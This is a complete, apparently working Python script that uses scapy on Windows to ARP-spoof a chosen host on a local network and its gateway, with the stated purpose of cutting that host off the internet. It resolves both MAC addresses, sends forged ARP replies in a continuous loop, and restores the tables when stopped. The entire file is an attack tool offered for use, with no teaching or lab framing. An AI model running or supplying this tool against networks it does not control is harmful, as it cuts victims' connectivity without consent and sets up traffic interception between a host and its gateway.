"""
arp_spoof.py - Cut a LAN client's internet access via ARP spoofing.
Windows only. Run as Administrator.

Usage:
    python arp_spoof.py <TARGET_IP> <GATEWAY_IP> [-i IFACE] [-t INTERVAL]
                      [--mac TARGET_MAC] [--gateway-mac GATEWAY_MAC]

Requires: scapy + Npcap (WinPcap API-compatible mode).
"""

import argparse
import ctypes
import ipaddress
import subprocess
import sys
import time

from scapy.all import ARP, Ether, conf, get_if_addr, get_if_hwaddr, sendp

conf.verb = 0
BCAST = "ff:ff:ff:ff:ff:ff"


def is_admin() -> bool:
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except AttributeError:
        return True


def run(cmd):
    try:
        return subprocess.run(
            cmd, capture_output=True, text=True, errors="ignore"
        ).stdout
    except OSError:
        return ""


def ping(ip: str, timeout_ms: int = 700) -> bool:
    try:
        return subprocess.run(
            ["ping", "-n", "2", "-w", str(timeout_ms), ip],
            capture_output=True,
        ).returncode == 0
    except OSError:
        return False


def flush_arp() -> None:
    run(["netsh", "interface", "ip", "delete", "arpcache"])


def read_arp_table(ip: str, own_ip: str):
    """Return the MAC for ip from the Windows ARP table, or None."""
    out = run(["arp", "-a", "-N", own_ip])
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 2 and parts[0] == ip:
            mac = parts[1].replace("-", ":").lower()
            if len(mac.split(":")) == 6:
                return mac
    return None


def resolve_mac(ip: str, iface: str, own_ip: str, own_mac: str, attempts: int = 5):
    """Ping to wake the host, then force ARP requests and poll the ARP table."""
    ping(ip, timeout_ms=500)
    for i in range(attempts):
        sendp(
            Ether(dst=BCAST, src=own_mac) / ARP(op=1, psrc=own_ip, pdst=ip),
            iface=iface,
            verbose=0,
        )
        time.sleep(1.0)
        mac = read_arp_table(ip, own_ip)
        if mac:
            return mac
    return None


def list_ipv4_ifaces():
    rows = []
    for name, iface in conf.ifaces.items():
        try:
            ip, mac = iface.ip, iface.mac
        except Exception:
            continue
        if ip and ip != "0.0.0.0" and mac:
            rows.append((name, ip, mac))
    return rows


def spoof(iface, own_mac, target_ip, target_mac, gateway_ip, gateway_mac):
    """Tell the target the gateway is us, and tell the gateway the target is us."""
    to_target = Ether(src=own_mac, dst=target_mac) / ARP(
        op=2, hwsrc=own_mac, psrc=gateway_ip, hwdst=target_mac, pdst=target_ip
    )
    to_gateway = Ether(src=own_mac, dst=gateway_mac) / ARP(
        op=2, hwsrc=own_mac, psrc=target_ip, hwdst=gateway_mac, pdst=gateway_ip
    )
    sendp([to_target, to_gateway], iface=iface, verbose=0)


def restore(iface, target_ip, target_mac, gateway_ip, gateway_mac):
    """Restore the real MAC mappings on both sides."""
    to_target = Ether(src=gateway_mac, dst=target_mac) / ARP(
        op=2, hwsrc=gateway_mac, psrc=gateway_ip, hwdst=target_mac, pdst=target_ip
    )
    to_gateway = Ether(src=target_mac, dst=gateway_mac) / ARP(
        op=2, hwsrc=target_mac, psrc=target_ip, hwdst=gateway_mac, pdst=gateway_ip
    )
    for _ in range(5):
        sendp([to_target, to_gateway], iface=iface, verbose=0)
        time.sleep(0.4)


def diagnose(target, gateway, iface, own_ip):
    print("\n--- DIAGNOSTICS ---")
    print(f"[?] ping {target}: {'OK' if ping(target) else 'NO REPLY'}")
    print(f"[?] ping {gateway}: {'OK' if ping(gateway) else 'NO REPLY'}")
    print(f"[?] ARP table entries for this interface ({own_ip}):")
    table = run(["arp", "-a", "-N", own_ip]).strip()
    print(table if table else "    <empty>")
    print("[?] IPv4 interfaces known to scapy (name / ip / mac):")
    for name, ip, mac in list_ipv4_ifaces():
        print(f"    {ip:<16} {mac:<18} {name}")
    print("-------------------\n")


def main():
    parser = argparse.ArgumentParser(
        description="Simple ARP spoofer that cuts a LAN client off the network."
    )
    parser.add_argument("target", help="Target IPv4 address, e.g. 192.168.1.50")
    parser.add_argument("gateway", help="Gateway/router IPv4 address, e.g. 192.168.1.1")
    parser.add_argument("-i", "--iface", help="Interface name (optional, auto-detected)")
    parser.add_argument(
        "-t", "--interval", type=float, default=1.5,
        help="Seconds between ARP bursts (default 1.5, lower if the target recovers)"
    )
    parser.add_argument("--mac", help="Target MAC, skips auto-detection")
    parser.add_argument("--gateway-mac", help="Gateway MAC, skips auto-detection")
    args = parser.parse_args()

    if not is_admin():
        sys.exit("[!] Run this from an elevated (Administrator) terminal.")

    for label, value in (("target", args.target), ("gateway", args.gateway)):
        try:
            ipaddress.IPv4Address(value)
        except ValueError:
            sys.exit(f"[!] {label} '{value}' is not a valid IPv4 address.")

    if args.target == args.gateway:
        sys.exit("[!] Target and gateway are the same address.")

    iface = args.iface or conf.route.route(args.target)[0]
    own_mac = get_if_hwaddr(iface)
    own_ip = get_if_addr(iface)

    print(f"[*] Interface  : {iface}")
    print(f"[*] Local IP   : {own_ip}")
    print(f"[*] Local MAC  : {own_mac}")

    if args.target == own_ip:
        print("[!] Target is this machine. Spoofing yourself will not cut anything.")

    print("[*] Flushing local ARP cache ...")
    flush_arp()
    time.sleep(1)

    if args.mac:
        target_mac = args.mac.lower()
        print(f"[*] Target MAC supplied manually: {target_mac}")
    else:
        print("[*] Resolving target MAC ...")
        target_mac = own_mac if args.target == own_ip else resolve_mac(
            args.target, iface, own_ip, own_mac
        )

    if not target_mac:
        diagnose(args.target, args.gateway, iface, own_ip)
        sys.exit(
            "[!] No ARP reply from target.\n"
            "    Fix: ping the target, confirm the IP is still leased, wake the device,\n"
            "    or pass its MAC manually with --mac AA:BB:CC:DD:EE:FF"
        )

    if args.gateway_mac:
        gateway_mac = args.gateway_mac.lower()
    else:
        print("[*] Resolving gateway MAC ...")
        gateway_mac = resolve_mac(args.gateway, iface, own_ip, own_mac)

    if not gateway_mac:
        diagnose(args.target, args.gateway, iface, own_ip)
        sys.exit("[!] No ARP reply from gateway. Pass it with --gateway-mac or check the address.")

    print(f"[*] Target     : {args.target} -> {target_mac}")
    print(f"[*] Gateway    : {args.gateway} -> {gateway_mac}")

    if target_mac == own_mac:
        print("[!] Target MAC equals local MAC. Check the target IP.")

    print(f"[*] Spoofing every {args.interval}s. Press Ctrl+C to stop and restore.\n")

    try:
        while True:
            spoof(iface, own_mac, args.target, target_mac, args.gateway, gateway_mac)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] Restoring ARP tables ...")
        restore(iface, args.target, target_mac, args.gateway, gateway_mac)
        print("[*] Done. Target connectivity should be back.")


if __name__ == "__main__":
    main()